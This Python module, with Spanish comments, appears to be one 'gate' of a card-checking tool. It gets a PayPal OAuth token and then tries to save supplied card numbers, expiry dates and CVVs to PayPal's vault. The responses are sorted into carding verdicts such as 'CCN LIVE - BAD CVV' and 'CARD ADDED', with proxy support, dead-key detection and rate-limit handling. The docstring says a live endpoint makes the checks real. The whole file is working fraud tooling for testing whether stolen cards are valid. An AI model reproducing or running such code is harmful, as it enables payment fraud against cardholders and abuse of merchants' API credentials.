"""Gate de PayPal: `/v1/vault/credit-cards` con OAuth2 previo.

Dos pasos: token de cliente (`grant_type=client_credentials`) y alta de tarjeta
en el vault. El alta es la validación: PayPal responde 201 con la tarjeta
guardada o 400 con el motivo.

Auth: Basic `client_id:client_secret` en el paso 1 y Bearer en el paso 2, igual
que el flujo documentado por PayPal. El perfil necesita `client_id` y
`client_secret` en `extra`.

Alcance: el sandbox de PayPal **no** valida tarjetas reales contra el emisor;
solo acepta sus tarjetas de prueba. Con `live` en el endpoint sí es real.
"""

from __future__ import annotations

from typing import TYPE_CHECKING

from ._common import basic, buscar, headers_basicos, json_de, post_json, requerido

if TYPE_CHECKING:
    from ..cardcheck import CardData

TOKEN_URL = "https://api.sandbox.paypal.com/v1/oauth2/token"

ISSUE_RULES: tuple[tuple[str, str, str], ...] = (
    ("CVV", "info", "CCN LIVE - BAD CVV"),
    ("SECURITY_CODE", "info", "CCN LIVE - BAD CVV"),
    ("EXPIRY", "danger", "BAD EXPIRY"),
    ("EXPIRATION", "danger", "BAD EXPIRY"),
    ("EXPIRED", "danger", "CARD EXPIRED"),
    ("CARD_NUMBER", "danger", "INCORRECT NUMBER"),
    ("INVALID_NUMBER", "danger", "INCORRECT NUMBER"),
    ("INSUFFICIENT", "info", "INSUFFICIENT FUNDS"),
    ("DECLINED", "info", "CARD DECLINED"),
    ("BLOCKED", "info", "CARD BLOCKED"),
)


def _tipo(numero: str) -> str:
    if numero.startswith("4"):
        return "visa"
    if numero[:2] in {"34", "37"}:
        return "amex"
    if numero[:2] in {"36", "38"} or numero[:4] in {"6011"}:
        return "discover"
    return "mastercard"


def _payload(card: CardData, ident: dict[str, str]) -> dict[str, object]:
    return {
        "type": _tipo(card.number),
        "number": card.number,
        "expire_month": card.month,
        "expire_year": card.year,
        "cvv2": card.cvc,
        "first_name": ident.get("firstname", "") or "TITULAR",
        "last_name": ident.get("lastname", "") or "PRUEBA",
        "billing_address": {
            "line1": ident.get("street", "") or "1 Main St",
            "city": ident.get("city", "") or "Ciudad",
            "state": ident.get("state", "") or "CA",
            "postal_code": ident.get("zip", "") or "00000",
            "country_code": (ident.get("country") or "MX").upper()[:2],
        },
    }


async def attempt(
    card: CardData,
    ident: dict[str, str],
    target,
    key: str,
    proxy,
    timeout: float,
    level: str = "charge",
) -> tuple[str, int]:
    cliente = requerido(target, "client_id")
    secreto = requerido(target, "client_secret")
    auth = basic(cliente, secreto)

    # Paso 1: token de aplicación.
    cuerpo_token, status_token = await post_json(
        TOKEN_URL,
        headers={
            "accept": "application/json",
            "content-type": "application/x-www-form-urlencoded",
            "authorization": auth,
        },
        cuerpo={"grant_type": "client_credentials"},
        proxy=proxy,
        timeout=timeout,
    )
    if status_token not in (200, 201):
        return cuerpo_token, status_token
    acceso = str(json_de(cuerpo_token).get("access_token") or "")
    if not acceso:
        return "sin access_token en la respuesta", 401

    # Paso 2: alta en el vault.
    return await post_json(
        target.endpoint,
        headers=headers_basicos(
            extra={
                "authorization": f"Bearer {acceso}",
                "paypal-request-id": f"probe-{card.number[-4:]}",
            }
        ),
        cuerpo=_payload(card, ident),
        proxy=proxy,
        timeout=timeout,
    )


def verdict(raw: str, status: int = 200) -> tuple[str, str]:
    if status == 0:
        return "danger", "NETWORK ERROR"
    dato = json_de(raw)
    if status in (200, 201) and dato.get("id"):
        return "success", "CARD ADDED"

    # Los detalles vienen en `details[].issue`.
    detalles = dato.get("details")
    if isinstance(detalles, list):
        texto = " ".join(
            f"{d.get('issue', '')} {d.get('description', '')}"
            for d in detalles
            if isinstance(d, dict)
        )
        if texto:
            return buscar(texto.upper(), ISSUE_RULES, ("danger", "RECHAZADA"))

    if status in (401, 403):
        return "dead", "CLAVE RECHAZADA"
    mensaje = str(dato.get("message") or dato.get("error_description") or "")
    if mensaje:
        return buscar(mensaje.upper(), ISSUE_RULES, ("danger", "ERROR API"))
    return "unknown", "UNKNOWN ERROR"


def is_dead(raw: str, status: int) -> bool:
    if status in (401, 403):
        return True
    return "invalid_client" in (raw or "").lower()


def is_rate_limited(raw: str, status: int) -> bool:
    return status == 429


def should_retry(status: int) -> bool:
    return status in (500, 502, 503, 504)


__all__ = ["attempt", "is_dead", "is_rate_limited", "should_retry", "verdict"]
